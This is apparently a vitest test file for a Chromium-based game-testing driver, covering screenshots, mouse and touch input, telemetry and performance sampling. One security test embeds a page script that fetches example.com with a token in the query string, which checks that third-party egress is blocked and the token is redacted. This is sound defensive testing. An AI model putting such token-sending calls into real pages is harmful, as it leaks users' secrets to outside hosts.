import fs from "node:fs";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { PNG } from "pngjs";
import { encodeModelFrame } from "../../src/evidence/screenshots.js";
import { withObservationId, type ActionSpec } from "../../src/contracts/action.js";
import type { TelemetryEvent } from "../../src/drivers/chromium/telemetry.js";
import { BUILTIN_PROFILES, type Profile, type Target } from "../../src/contracts/manifest.js";
import type { Observation } from "../../src/contracts/observation.js";
import { ChromiumDriver } from "../../src/drivers/chromium/chromium-driver.js";
import { resolveTarget } from "../../src/target/resolver.js";
import {
  FIXTURES_DIR,
  removeDir,
  sleep,
  tempDir,
  waitForCondition,
} from "../helpers.js";

const dirs: string[] = [];
const drivers: ChromiumDriver[] = [];
const blocked: TelemetryEvent[] = [];

afterEach(async () => {
  for (const d of drivers.splice(0)) await d.close().catch(() => {});
  for (const d of dirs.splice(0)) removeDir(d);
});

function profile(id: string): Profile {
  const p = BUILTIN_PROFILES.find((x) => x.id === id);
  if (!p) throw new Error(`missing profile ${id}`);
  return p;
}

async function setup(
  dir: string,
  profileId: string,
  opts: { query?: string; perfSampling?: boolean; allowReload?: boolean } = {},
): Promise<{ driver: ChromiumDriver; runDir: string }> {
  const runDir = tempDir("gqa-driver-run-");
  dirs.push(runDir);
  const target: Target = {
    id: "fixture",
    type: "static-dir",
    dir,
    entry: "index.html",
    ...(opts.query ? { query: opts.query } : {}),
  };
  const resolved = await resolveTarget(target, { baseDir: FIXTURES_DIR });
  const driver = new ChromiumDriver({
    runId: "run_driver0001",
    profile: profile(profileId),
    target: resolved,
    runDir,
    quotaBytes: 25_000_000,
    perfSampling: opts.perfSampling ?? false,
    allowReload: opts.allowReload ?? false,
  });
  drivers.push(driver);
  await driver.start();
  return { driver, runDir };
}

function probe(obs: Observation): Record<string, unknown> {
  return (obs.probe ?? {}) as Record<string, unknown>;
}

function hint(obs: Observation): ActionSpec {
  return probe(obs)["hint"] as ActionSpec;
}

async function performHint(driver: ChromiumDriver, obs: Observation): Promise<Observation> {
  const spec = hint(obs);
  await driver.perform(withObservationId(spec, obs.observationId), obs);
  return driver.observe();
}

describe("ChromiumDriver desktop", () => {
  it("takes one PNG capture and derives WebP evidence and JPEG model input from it", async () => {
    const { driver, runDir } = await setup(path.join(FIXTURES_DIR, "dom-menu-game"), "desktop");
    const capture = vi.spyOn(driver["page"]!, "screenshot");
    const cdp = vi.spyOn(driver["cdp"]!, "send");
    try {
      const obs = await driver.observe({ critical: true });
      expect(capture).toHaveBeenCalledTimes(1);
      expect(capture).toHaveBeenCalledWith({ type: "png", scale: "css" });
      expect(cdp.mock.calls.some(([method]) => method === "Page.captureScreenshot")).toBe(false);
      const evidence = fs.readFileSync(path.join(runDir, obs.screenshotRelPath!));
      expect(obs.screenshotRelPath).toMatch(/_thumb\.webp$/);
      expect(evidence.toString("ascii", 8, 12)).toBe("WEBP");
      const png = fs.readFileSync(path.join(runDir, obs.fullPngRelPath!));
      expect(driver.getLatestFullFrameDataUrl()).toBe("data:image/png;base64," + png.toString("base64"));
      const jpeg = encodeModelFrame(PNG.sync.read(png));
      expect(driver.getLatestFrameDataUrl()).toBe("data:image/jpeg;base64," + jpeg.buffer.toString("base64"));
      const recovery = encodeModelFrame(PNG.sync.read(png), 92);
      expect(driver.getLatestRecoveryFrameDataUrl()).toBe("data:image/jpeg;base64," + recovery.buffer.toString("base64"));
      expect(jpeg.width).toBe(obs.viewportCss.width);
      expect(jpeg.height).toBe(obs.viewportCss.height);
      expect(capture).toHaveBeenCalledTimes(1);
      expect(obs.imagePixels).toEqual(obs.viewportCss);
    } finally {
      capture.mockRestore();
      cdp.mockRestore();
    }
  });
  it("navigates the DOM menu with real mouse taps", async () => {
    const { driver } = await setup(path.join(FIXTURES_DIR, "dom-menu-game"), "desktop");
    let obs = await driver.observe();
    expect(probe(obs)["screen"]).toBe("menu");
    expect(obs.viewportCss).toEqual({ width: 1440, height: 900 });
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("level1");
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("level2");
    expect(probe(obs)["level"]).toBe(2);
  });

  it("solves the canvas drag puzzle with real mouse drags", async () => {
    const { driver } = await setup(path.join(FIXTURES_DIR, "canvas-drag-puzzle"), "desktop");
    let obs = await driver.observe();
    expect(probe(obs)["screen"]).toBe("level1");
    obs = await performHint(driver, obs);
    obs = await performHint(driver, obs);
    expect(probe(obs)["solved"]).toBe(true);
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("level2");
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("complete");
  });
});

describe("ChromiumDriver mobile CDP touch", () => {
  it("solves the puzzle with touch drags and emits touchstart -> touchmove -> touchend", async () => {
    const { driver } = await setup(path.join(FIXTURES_DIR, "canvas-drag-puzzle"), "mobile-portrait");
    let obs = await driver.observe();
    expect(obs.viewportCss).toEqual({ width: 390, height: 844 });
    const firstSpec = hint(obs);
    expect(firstSpec.kind).toBe("drag");
    // Short drag keeps the full touch sequence inside the probe's last-10 window.
    const shortSpec = { ...firstSpec, durationMs: 80 } as ActionSpec;
    await driver.perform(withObservationId(shortSpec, obs.observationId), obs);
    obs = await driver.observe();
    const logAfterFirst = probe(obs)["touchLog"] as string[];
    expect(logAfterFirst).toContain("touchstart");
    expect(logAfterFirst).toContain("touchmove");
    expect(logAfterFirst).toContain("touchend");
    expect(logAfterFirst.indexOf("touchstart")).toBeLessThan(logAfterFirst.indexOf("touchmove"));
    expect(logAfterFirst.lastIndexOf("touchmove")).toBeLessThan(logAfterFirst.indexOf("touchend"));

    obs = await performHint(driver, obs);
    expect(probe(obs)["solved"]).toBe(true);
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("level2");
    obs = await performHint(driver, obs);
    expect(probe(obs)["screen"]).toBe("complete");
  });

  it("dispatches touchcancel when a drag is aborted and releases inputs", async () => {
    const { driver } = await setup(path.join(FIXTURES_DIR, "canvas-drag-puzzle"), "mobile-portrait");
    const obs = await driver.observe();
    const spec = hint(obs);
    expect(spec.kind).toBe("drag");
    const controller = new AbortController();
    const promise = driver.perform(withObservationId(spec, obs.observationId), obs, controller.signal);
    setTimeout(() => controller.abort(), 300);
    await expect(promise).rejects.toMatchObject({ name: "AbortError" });
    await driver.releaseInputs();
    await sleep(150);
    const after = await driver.observe();
    const p = probe(after);
    expect(p["touchCancelCount"] as number).toBeGreaterThanOrEqual(1);
    expect(p["touchLog"] as string[]).toContain("touchcancel");
  });
});

describe("ChromiumDriver security & perf", () => {
  it("blocks third-party egress and records network.blocked_by_policy without game errors", async () => {
    const siteDir = tempDir("gqa-egress-site-");
    dirs.push(siteDir);
    fs.writeFileSync(
      path.join(siteDir, "index.html"),
      `<!doctype html><html><body><h1>Egress test</h1>
<script>
  fetch('https://example.com/collect?token=abc').catch(function(){});
  var img = new Image();
  img.src = 'https://example.com/pixel.png';
</script></body></html>`,
    );
    const { driver } = await setup(siteDir, "desktop");
    const obs = await driver.observe();
    expect(obs.url.startsWith("http://127.0.0.1:")).toBe(true);
    await waitForCondition(() => {
      const events = driver.drainTelemetry();
      blocked.push(...events.filter((e) => e.type === "network.blocked_by_policy"));
      return blocked.some((e) => e.type === "network.blocked_by_policy" && e.url.includes("example.com"));
    }, 5000, "blocked egress event");
    expect(blocked.length).toBeGreaterThanOrEqual(1);
    for (const ev of blocked) {
      if (ev.type === "network.blocked_by_policy") {
        expect(ev.url).not.toContain("token=abc");
        expect(ev.reason.length).toBeGreaterThan(0);
      }
    }
    // page did not navigate away
    expect(driver.pageUrl.startsWith("http://127.0.0.1:")).toBe(true);
  });

  it("records console errors, page errors and non-2xx network responses in telemetry", async () => {
    const siteDir = tempDir("gqa-telemetry-site-");
    dirs.push(siteDir);
    fs.writeFileSync(
      path.join(siteDir, "index.html"),
      `<!doctype html><html><body><h1>Telemetry</h1>
<script>
  console.error('boom-console');
  fetch('/missing.json').catch(function(){});
  setTimeout(function(){ throw new Error('boom-page'); }, 20);
</script></body></html>`,
    );
    const { driver } = await setup(siteDir, "desktop");
    await driver.observe();
    await sleep(500);
    const events = driver.drainTelemetry();
    expect(
      events.some((e) => e.type === "console.event" && e.level === "error" && e.text.includes("boom-console")),
    ).toBe(true);
    expect(events.some((e) => e.type === "page.error" && e.message.includes("boom-page"))).toBe(true);
    expect(
      events.some((e) => e.type === "network.non2xx" && e.status === 404 && e.url.includes("missing.json")),
    ).toBe(true);
  });

  it("samples rAF/longtask/heap and detects WebGL context loss", async () => {
    const { driver } = await setup(path.join(FIXTURES_DIR, "webgl-camera-box"), "desktop", {
      perfSampling: true,
      query: "bug=context-loss",
    });
    await driver.observe();
    await sleep(1800);
    const sample = await driver.samplePerf();
    expect(sample).not.toBeNull();
    expect(sample!.type).toBe("perf.sample");
    expect(sample!.rafP50Ms).not.toBeNull();
    expect(sample!.longTasks).toBeGreaterThanOrEqual(0);
    expect(sample!.webglContextLost).toBeGreaterThanOrEqual(1);
    const obs = await driver.observe();
    expect(probe(obs)["contextLost"]).toBe(true);
  });
});

